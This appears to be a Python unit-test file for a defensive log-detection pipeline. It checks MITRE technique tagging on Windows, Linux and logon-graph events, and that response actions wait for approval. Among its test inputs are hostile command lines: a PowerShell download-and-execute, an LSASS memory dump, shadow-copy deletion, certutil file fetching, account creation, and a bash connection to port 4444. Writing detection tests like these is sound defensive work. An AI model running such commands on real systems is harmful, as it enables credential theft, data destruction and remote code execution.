"""Windows, Linux and logon-graph detection added for M05-02, M05-03 and M06-02."""
import json
import random
import unittest

from blue import simulate as s
from blue.detect import extract, rules
from blue.lateral import movements
from blue.normalize import ParseError, attribute_actors, normalize
from tests.common import pipeline

T = s.START + 10.0
SYSMON = "Microsoft-Windows-Sysmon"
# Copied from the lab VM (Ubuntu 24.04), shortened. The 0x1D byte is really there.
REAL = [
    'node=blue-lab-ubuntu type=SYSCALL msg=audit(1798244010.769:1166): arch=c000003e syscall=257 success=yes exit=3 auid=1000 uid=0 ses=53 comm="tee" exe="/usr/bin/tee" subj=unconfined key="systemd_persist"\x1dARCH=x86_64 SYSCALL=openat AUID="labadmin" UID="root"',
    'node=blue-lab-ubuntu type=SYSCALL msg=audit(1798244010.776:1169): arch=c000003e syscall=42 success=no exit=-111 auid=1000 uid=1000 ses=53 comm="bash" exe="/usr/bin/bash" subj=unconfined key="outbound"\x1dARCH=x86_64 SYSCALL=connect AUID="labadmin" UID="labadmin"',
    'node=blue-lab-ubuntu type=SOCKADDR msg=audit(1798244010.776:1169): saddr=0200115CC0A838010000000000000000\x1dSADDR={ saddr_fam=inet laddr=192.168.56.1 lport=4444 }',
    'node=blue-lab-ubuntu type=SYSCALL msg=audit(1798244011.814:1175): arch=c000003e syscall=263 success=yes exit=0 auid=1000 uid=0 ses=53 comm="rm" exe="/usr/bin/rm" subj=unconfined key="systemd_persist"\x1dARCH=x86_64 SYSCALL=unlinkat AUID="labadmin" UID="root"',
]


def events(logs):
    return attribute_actors([normalize(*x) for x in logs])


def techniques(logs):
    return [h[0] for h in rules(events(logs))]


class Linux(unittest.TestCase):
    def test_real_audit_records(self):
        unit, call, address, removed = events(("linux", x) for x in REAL)
        self.assertEqual((unit.kind, unit.user, unit.mitre_hint), ("systemd_write", "labadmin", "T1543.002"))
        self.assertEqual((call.kind, call.process, call.dst_ip, call.attrs["port"]), ("connect", "bash", "192.168.56.1", 4444))
        self.assertEqual((address.user, removed.kind), ("labadmin", "audit_other"))
        self.assertEqual(techniques(("linux", x) for x in REAL), ["T1059.004"])
        self.assertEqual(techniques([("linux", REAL[2]), ("linux", REAL[1])]), ["T1059.004"])      # records may arrive in either order
        self.assertEqual(techniques([("linux", REAL[1])]), [])                                     # no address, no claim

    def test_local_and_non_ip_sockets_are_ignored(self):
        with self.assertRaises(ParseError):
            normalize("linux", REAL[2].replace("inet", "local"))
        self.assertEqual(techniques(s.connect(T, "u", "recon-db", "bash", "127.0.0.1", 9)), [])
        f = extract(events(s.connect(T, "u", "recon-db", "curl", "10.10.0.30", 443) + s.connect(T + 1, "u", "recon-db", "curl", "10.10.0.30", 4444)))
        self.assertEqual(f["odd_outbound"], 1)

    def test_systemd_needs_a_suspicious_session(self):
        login = lambda ok: s.ssh(T + ok, "u", "10.20.0.9", bool(ok), "recon-db")
        self.assertEqual(techniques([login(1), s.unit(T + 5, "u", "recon-db")]), [])
        self.assertEqual(techniques([login(0), login(1), s.unit(T + 5, "u", "recon-db")]), ["T1543.002"])


class Windows(unittest.TestCase):
    def test_commands(self):
        for command, want in {
            "powershell.exe -NoP -Enc SQBFAFgAIAAoAE4AZQB3AC0A": "T1059.001", 'p^owershell -e "SQBFAFgAIAAoAE4AZQB3AC0A"': "T1059.001",
            "powershell -c IEX (New-Object Net.WebClient).DownloadString('http://x')": "T1059.001",
            r"rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 624 C:\t.dmp full": "T1003.001", "vssadmin delete shadows /all /quiet": "T1490",
            "wmic /node:10.10.0.5 process call create calc.exe": "T1047", "certutil.exe -urlcache -split -f http://x/a a.exe": "T1105", "net user bob P4ss /add": "T1136.001",
            "powershell.exe -ExecutionPolicy Bypass -File C:\\deploy.ps1": None, "powershell -Encoding utf8 Get-Content a.txt": None, "net user bob": None, "net use z: /add": None,
            "certutil -verify cert.cer": None, "wmic process list": None, "vssadmin list shadows": None, "": None}.items():
            self.assertEqual(normalize(*s.proc(T, "u", "app01", command or " x")).mitre_hint, want, command)

    def test_persistence_events(self):
        make = lambda i, provider=None, **data: normalize("windows", json.dumps({"TimeCreated": "2026-12-01T00:00:10+00:00", "EventID": i, "Computer": "APP01", "EventData": data} | ({"Provider": provider} if provider else {})))
        run = r"HKU\S-1-5-21\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\x"
        for e, kind, user in (
            (make(13, SYSMON, TargetObject=run, Details="a.exe", User="LAB\\Bob", Image="reg.exe"), "registry_run", "bob"),
            (make(13, SYSMON, TargetObject=r"HKLM\SOFTWARE\App\Setting", Details="1", User="LAB\\Bob"), "registry_other", "bob"),
            (make(4657, ObjectName=r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce", ObjectValueName="x", NewValue="a.exe", SubjectUserName="Bob"), "registry_run", "bob"),
            (make(20, SYSMON, Name="x", Destination="a.exe", User="LAB\\Bob"), "wmi_persist", "bob"),
            (make(4698, TaskName="\\x", TaskContent="<x/>", SubjectUserName="Bob"), "task_create", "bob"),
            (make(7045, "Service Control Manager", ServiceName="x", ImagePath="a.exe"), "service_install", None),
            (make(1, SYSMON, CommandLine="vssadmin delete shadows /all", Image="vssadmin.exe", User="LAB\\Bob"), "process_start", "bob")):
            self.assertEqual((e.kind, e.user, e.host_id), (kind, user, "app01"))
        for i, provider in ((1, None), (13, None), (20, "Other"), (4624, SYSMON)):       # the same number from another provider means something else
            with self.assertRaises(ParseError):
                make(i, provider)

    def test_xml_provider(self):
        xml = ("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>1</EventID>"
               "<TimeCreated SystemTime='2026-12-01T00:00:10.1234567Z'/><Computer>APP01.lab.local</Computer></System><EventData><Data Name='CommandLine'>vssadmin delete shadows</Data>"
               "<Data Name='User'>LAB\\Bob</Data></EventData></Event>")
        self.assertEqual((normalize("windows", xml).mitre_hint, normalize("windows", xml).user), ("T1490", "bob"))

    def test_autostart_rules(self):
        login = [s.logon(T, "u", "10.20.0.9", True, "app01")]
        for how, technique in (("run_key", "T1547.001"), ("task", "T1053.005"), ("service", "T1543.003")):
            self.assertEqual(techniques(login + [s.persist(T + 5, "u", "app01", how, r"C:\Program Files\App\a.exe")]), [])
            self.assertEqual(techniques(login + [s.persist(T + 5, "u", "app01", how, r"C:\Users\Public\a.exe")]), [technique])
        self.assertEqual(techniques(login + [s.persist(T + 5, "u", "app01", "wmi", "a.exe")]), ["T1546.003"])


class Graph(unittest.TestCase):
    hop = staticmethod(lambda t, a, b, user="u": s.ssh(s.START + t, user, a, True, b))
    names = staticmethod(lambda ip: {ip: h for h, ip in s.SERVERS.items()}.get(ip, ip))

    def run_graph(self, logs):
        return [c for cs in movements(events(logs), self.names).values() for c in cs]

    def test_chain(self):
        a, b = self.hop(0, "10.20.0.9", "support-assistant"), self.hop(600, "10.10.0.40", "recon-db", "other")
        c, = self.run_graph([a, b])
        self.assertIn("10.20.0.9 -> support-assistant -> recon-db", c.reason)
        self.assertEqual((c.technique, len(c.evidence), c.features[0]["value"]), ("T1021.004", 2, 2))
        self.assertEqual(self.run_graph([a]), [])
        self.assertEqual(self.run_graph([self.hop(700, "10.20.0.9", "support-assistant"), b]), [])      # wrong order in time
        self.assertEqual(self.run_graph([a, self.hop(5 * 3600, "10.10.0.40", "recon-db")]), [])         # too far apart
        self.assertEqual(self.run_graph([a, self.hop(60, "10.10.0.40", "support-assistant")]), [])      # to itself
        self.assertEqual(self.run_graph([a, self.hop(600, "10.10.0.40", "recon-db", "web$")]), [])      # machine account

    def test_known_routes_are_quiet(self):
        self.assertEqual(len(self.run_graph(s.campaign(random.Random(1), s.START, "10.20.0.9", "day_jump"))), 1)       # first day only
        self.assertEqual(self.run_graph(s.campaign(random.Random(1), s.START, "10.20.0.9", "day_users")), [])

    def test_fan_out(self):
        logs = [self.hop(i * 60, "10.20.0.9", h) for i, h in enumerate(sorted(s.SERVERS))]
        c, = self.run_graph(logs)
        self.assertEqual(c.features[0]["value"], 6)
        self.assertEqual(self.run_graph(logs[:3]), [])

    def test_pipeline_warns_about_the_origin_and_the_stepping_stone(self):
        p = pipeline()
        p.ingest([self.hop(0, "10.20.0.9", "support-assistant")])
        self.assertFalse(p.incidents)
        p.ingest([self.hop(600, "10.10.0.40", "recon-db", "other")])       # comes from another address, in another batch
        i, = p.incidents.values()
        r = p.record(i)
        self.assertEqual((i["actor"], i["label"], r["mitre_technique_ids"]), ("10.20.0.9", "uncertain", ["T1021.004"]))
        self.assertEqual({(a.intent, a.target, a.status) for a in i["actions"]}, {("isolate_host", "support-assistant", "pending_approval"), ("block_ip", "10.20.0.9", "pending_approval")})
        self.assertFalse(p.soar.enforced)


class Knowledge(unittest.TestCase):
    def test_every_technique_has_advice(self):
        from blue.normalize import COMMANDS, PERSISTENCE
        from blue.triage import KB
        used = {t for t, _ in COMMANDS} | {t for t, _ in PERSISTENCE.values()} | {"T1059.004", "T1021", "T1021.004"}
        self.assertLessEqual(used, {k["id"] for k in KB})


if __name__ == "__main__":
    unittest.main()
